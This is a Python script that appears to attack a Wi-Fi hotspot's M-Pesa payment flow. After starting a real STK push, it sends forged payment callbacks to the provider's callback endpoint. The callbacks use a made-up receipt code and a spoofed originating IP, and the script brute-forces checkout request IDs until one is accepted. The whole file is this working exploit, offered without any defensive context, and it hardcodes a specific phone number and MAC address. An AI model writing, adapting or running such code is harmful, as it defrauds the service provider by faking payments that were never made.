
import uuid
import pprint
import json
from datetime import datetime
from zoneinfo import ZoneInfo

import get_id
import txn_code
import lightspeed
from datetime import datetime, timedelta
from zoneinfo import ZoneInfo


EAT = ZoneInfo("Africa/Nairobi")

MAC_ADDRESS = "E4:A7:A0:D7:D6:06"
PHONE_NUMBER = "254101860601"
PHONE_SUFFIX = "101860601"
SITE = "EGERTON"
SITE_PACKAGE_ID = "feaed9b8-2748-4288-a022-9427ed1a3805"
AMOUNT = 500
ROUTER_ID = "f67301ac-3ecc-4071-bbeb-ba2a0b63ba5e"

CALLBACK_URL = "https://connect.lightspeed24x7.com/hotspot/mpesa/callback"
ORIGINATING_IP = "196.201.212.74"
BUSINESS_SHORTCODE = "5461636"


def now_eat():
    return datetime.now(EAT)


def log_timestamp(label, timestamp):
    timestamp = timestamp.astimezone(EAT)

    print(f"\n========== {label} ==========")
    print(f"Date:       {timestamp.strftime('%Y-%m-%d')}")
    print(f"Time:       {timestamp.strftime('%H:%M:%S.%f')}")
    print(f"Timezone:   {timestamp.strftime('%Z (UTC%z)')}")
    print(f"ISO 8601:   {timestamp.isoformat(timespec='microseconds')}")
    print("=" * (len(label) + 22))



def send_callback(component, date_time, transaction_datetime_for_callback):
    date, time = date_time

    checkout_datetime = datetime.strptime(
        date + time,
        "%d%m%Y%H%M%S"
    ).replace(tzinfo=EAT)

    checkout_datetime -= timedelta(seconds=1)

    date = checkout_datetime.strftime("%d%m%Y")
    time = checkout_datetime.strftime("%H%M%S")

    checkout_request_id = get_id.generate_checkout_request_id(
        phone_suffix=PHONE_SUFFIX,
        unknown=component,
        date=date,
        time=time
    )

    print(f"Checkout request id: {checkout_request_id}")

    return lightspeed.send_mpesa_callback(
        url=CALLBACK_URL,
        originating_ip=ORIGINATING_IP,
        amount=AMOUNT,
        receipt_number=txn_code.generate_mpesa_code(),
        transaction_date=transaction_datetime_for_callback,
        phone_number=int(PHONE_NUMBER),
        checkout_request_id=checkout_request_id,
        merchant_request_id=str(uuid.uuid4()),
        business_shortcode=BUSINESS_SHORTCODE,
        timeout=15
    )


def main():
    print("\nInitiating STK Push...")

    stk_response = lightspeed.initiate_stk_push(
        mac_address=MAC_ADDRESS,
        phone_number=PHONE_NUMBER,
        site=SITE,
        site_package_id=SITE_PACKAGE_ID,
        amount=AMOUNT,
        router_id=ROUTER_ID
    )

    stk_response_received_at = now_eat()

    print("\nSTK prompt response:")
    pprint.pprint(stk_response)

    if stk_response.get("status") != "STK_SENT":
        print("\nSTK Prompt returned an unexpected payload.")
        log_timestamp("STK RESPONSE RECEIVED", stk_response_received_at)
        return

    stk_accepted_at = stk_response_received_at

    log_timestamp("STK PROMPT ACCEPTED", stk_accepted_at)

    checkout_request_id_date_time = get_id.generate_date_time(
        date_for="checkout"
    )

    print(
        f"\nGenerated date and time for checkout request id: "
        f"{checkout_request_id_date_time}"
    )

    transaction_datetime_for_callback = get_id.generate_date_time(
        date_for="callback"
    )

    print(
        f"Transaction DateTime For Callback: "
        f"{transaction_datetime_for_callback}"
    )

    components = [f"{i:03d}" for i in range(1000)]

    for component in components:

        callback_response = send_callback(
            component,
            checkout_request_id_date_time,
            transaction_datetime_for_callback
        )

        callback_response_received_at = now_eat()

        print("\nCallback response:")
        pprint.pprint(callback_response)

        response_data = json.loads(
            callback_response.get("response", "{}")
        )

        if response_data.get("status") == "IGNORED":
            print(f'\nComponent "{component}" is invalid ❌')
            # break
            continue

        else:
            callback_accepted_at = callback_response_received_at

            print(f'\nComponent "{component}" accepted ✅')

            log_timestamp(
                "CALLBACK ACCEPTED",
                callback_accepted_at
            )

            elapsed = (
                callback_accepted_at - stk_accepted_at
            ).total_seconds()

            print(
                f"\nTime between STK acceptance and callback acceptance: "
                f"{elapsed:.6f} seconds"
            )

            break


if __name__ == "__main__":
    main()
